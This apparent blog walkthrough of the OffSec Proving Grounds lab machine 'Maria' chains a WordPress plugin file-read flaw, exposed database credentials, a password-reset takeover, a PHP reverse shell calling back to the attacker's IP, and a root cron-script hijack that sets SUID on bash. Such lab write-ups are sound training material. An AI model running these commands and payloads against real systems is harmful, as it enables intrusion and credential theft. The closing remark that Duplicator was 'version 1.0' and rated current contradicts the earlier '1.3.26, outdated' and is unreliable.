---
layout: post
title: "Offsec Proving Grounds - Maria Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, wordpress, lfi, cve-2020-11738, credential-exposure, php-shell, cron-hijack, privesc]
img: ":2025-12-01-maria/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

Type:: Writeup
Subject:: Maria — Proving Grounds

# Maria — Proving Grounds

**IP:** 192.168.171.167
**OS:** Linux (Debian 10)
**Stack:** WordPress 5.7.1, Apache 2.4.38, MariaDB 10.3.27, vsftpd 3.0.3
**Vulnerability Chain:** Duplicator LFI → automysqlbackup creds → MySQL → easy-wp-smtp password reset → WP admin → theme shell → writable backup script → root

## Overview

Maria is a Linux box running WordPress with two vulnerable plugins: Duplicator and easy-wp-smtp. I chained an unauthenticated file read through Duplicator to extract database credentials from the automysqlbackup config, then used those creds to connect to MySQL and discover the easy-wp-smtp debug log filename. After triggering a password reset and reading the reset link from the debug log, I gained WordPress admin access and injected a reverse shell via the theme editor. Privilege escalation came through a writable post-backup script that runs as root via the automysqlbackup daily cron.

## Reconnaissance

### 2.1 Port Scan

```bash
nmap -p 21,22,80,3306 -sCV -A 192.168.171.167
```

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.3 (anonymous login, downloads disabled) |
| 22 | SSH | OpenSSH 7.9p1 Debian |
| 80 | HTTP | Apache 2.4.38, WordPress 5.7.1 |
| 3306 | MySQL | MariaDB 10.3.27 |

### 2.2 Service Enumeration

I connected to FTP anonymously and found an `automysqlbackup` directory structure under `/srv/ftp/`. However, `download_enable=NO` in vsftpd.conf prevented any file downloads — I confirmed this by reading the config via LFI later.

I ran WPScan with aggressive plugin detection:

```bash
wpscan --url http://192.168.171.167 --enumerate ap,at,u --plugins-detection aggressive
```

Three plugins identified:

- **duplicator 1.3.26** — outdated
- **easy-wp-smtp 1.4.1** — outdated
- **akismet** — version unknown

One user found: **administrator**

## Vulnerability Identification

**Duplicator 1.3.26 — Unauthenticated Arbitrary File Read (CVE-2020-11738)**

I ran `searchsploit duplicator 1.3` and found EDB-50420. This allows reading any file on the server without authentication through the `duplicator_download` AJAX action.

**easy-wp-smtp 1.4.1 — Debug Log Exposure**

When debug mode is enabled, this plugin logs all outgoing emails — including password reset links — to a text file accessible via the web. The filename is stored in the WordPress options table.

**automysqlbackup POSTBACKUP Script — Writable by www-data**

The automysqlbackup config specifies a `POSTBACKUP` script path under the WordPress directory. Since the web root is owned by www-data, I could create this script and have it execute as root when the daily cron fires.

## Exploitation

### 3.1 Duplicator LFI — Reading System Files

I used the EDB-50420 exploit to read critical files:

```bash
python3 50420.py http://192.168.171.167 /etc/passwd
```

This revealed a local user `joseph`. I then read the WordPress config:

```bash
python3 50420.py http://192.168.171.167 /var/www/html/wordpress/wp-config.php
```

DB credentials found: `wordpress:wordpress` — but this user was restricted to localhost connections only.

### 3.2 automysqlbackup Config — Better Credentials

I read the automysqlbackup configuration file:

```bash
python3 50420.py http://192.168.171.167 /etc/default/automysqlbackup
```

This revealed: `backup:EverydayAndEverynight420` for MySQL access, and a POSTBACKUP script path at `/var/www/html/wordpress/backup_scripts/backup-post`.

### 3.3 MySQL Access — Dumping WordPress Hashes

I connected remotely with the backup credentials:

```bash
mysql -h 192.168.171.167 -u backup -p'EverydayAndEverynight420' --skip-ssl
```

```sql
use wordpress;
SELECT user_login, user_pass FROM wp_users;
```

Found: `admin:$P$BQRpFYXVT4fNnin4CFuOiqUHRWchS40`

I also queried the easy-wp-smtp options to find the debug log filename:

```sql
SELECT option_value FROM wp_options WHERE option_name = 'swpsmtp_options';
```

Debug log filename: `6a7ff7c8a11fd_debug_log.txt`

### 3.4 Password Reset via easy-wp-smtp Debug Log

I triggered a password reset for the `admin` account, then read the debug log to retrieve the reset link:

```bash
curl -s -X POST "http://192.168.171.167/wp-login.php?action=lostpassword" \
  -d "user_login=admin&redirect_to=&wp-submit=Get+New+Password"
curl -s "http://192.168.171.167/wp-content/plugins/easy-wp-smtp/6a7ff7c8a11fd_debug_log.txt"
```

The debug log output contained the full reset URL in the email body:

```
To: admin@maria
Subject: [Maria] Password Reset Request
...
http://192.168.171.167/wp-login.php?action=rp&key=<token>&login=admin
```

I pasted that URL into a browser, which loaded the WordPress password reset form. I entered a new password (`Password1!`) and submitted it, completing the takeover of the admin account.

### 3.5 WordPress Admin → Reverse Shell

I logged into wp-admin with `admin:Password1!` and navigated to **Appearance → Theme Editor → Twenty Twenty → 404.php**. I replaced the entire file contents with a [pentestmonkey PHP reverse shell](https://github.com/pentestmonkey/php-reverse-shell), setting `$ip = '192.168.45.188'` and `$port = 80` inside the payload, then clicked **Update File**.

Port 80 was chosen because it is commonly allowed outbound through host-based firewalls on Linux boxes, increasing the chance of the callback succeeding.

I started the listener on my attack machine (using `rlwrap` for arrow-key history in the resulting shell), then triggered the shell by requesting the 404 page:

```bash
rlwrap -r -f . nc -nlvp 80
```

```bash
curl http://192.168.171.167/wp-content/themes/twentytwenty/404.php
```

Shell received as `www-data`. I captured the local flag:

```bash
hostname && whoami && cat /var/www/local.txt && ip a
```

## Privilege Escalation

### 4.1 Writable POSTBACKUP Script → Root

The `backup_scripts/` directory under the WordPress root was owned by `www-data`. I confirmed the automysqlbackup cron schedule by reading its cron file:

```bash
cat /etc/cron.d/automysqlbackup
# or:
cat /etc/cron.daily/automysqlbackup
```

The cron entry executed as root and called the script at the `POSTBACKUP` path daily. I created the script to set the SUID bit on `/bin/bash`:

```bash
mkdir -p /var/www/html/wordpress/backup_scripts
echo 'chmod +s /bin/bash' > /var/www/html/wordpress/backup_scripts/backup-post
chmod +x /var/www/html/wordpress/backup_scripts/backup-post
```

After waiting for the cron to fire (or in this case, it had already run since the machine was started fresh), I confirmed the SUID bit:

```bash
ls -la /bin/bash
# -rwsr-sr-x 1 root root
```

```bash
bash -p
whoami
# root
```

The `-p` flag tells bash to honour the SUID bit and preserve the elevated effective UID rather than dropping it on startup.

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
maria
root
a684cd7234758562de9f5c3c1dd5a459
inet 192.168.171.167/24
```

## What I Learned

**What worked:** The WordPress attack flow — WPScan with aggressive plugin detection, `searchsploit` on every plugin found, chaining the Duplicator LFI into credential extraction and the easy-wp-smtp debug log for password reset. This is exactly the methodology I missed on the OSCP exam.

**What I got stuck on:** FTP downloads were disabled (`download_enable=NO`), which initially seemed like a dead end. The LFI made FTP irrelevant — I could read everything through the web. Also, the MySQL `wordpress` user was localhost-only, but the `backup` user from automysqlbackup worked remotely.

**Key takeaway:** Always `searchsploit` every plugin WPScan finds — even ones marked "up to date." The Duplicator plugin was version 1.0 (the only version that exists) so WPScan called it current, but it's been vulnerable since 2020. The attack chain from LFI → DB creds → password reset → admin → theme shell is a pattern I need to execute in under 20 minutes on exam day.

## References

- <https://www.exploit-db.com/exploits/50420> (Duplicator 1.3.26 LFI, CVE-2020-11738)
- <https://github.com/brightio/penelope> (Penelope shell handler)
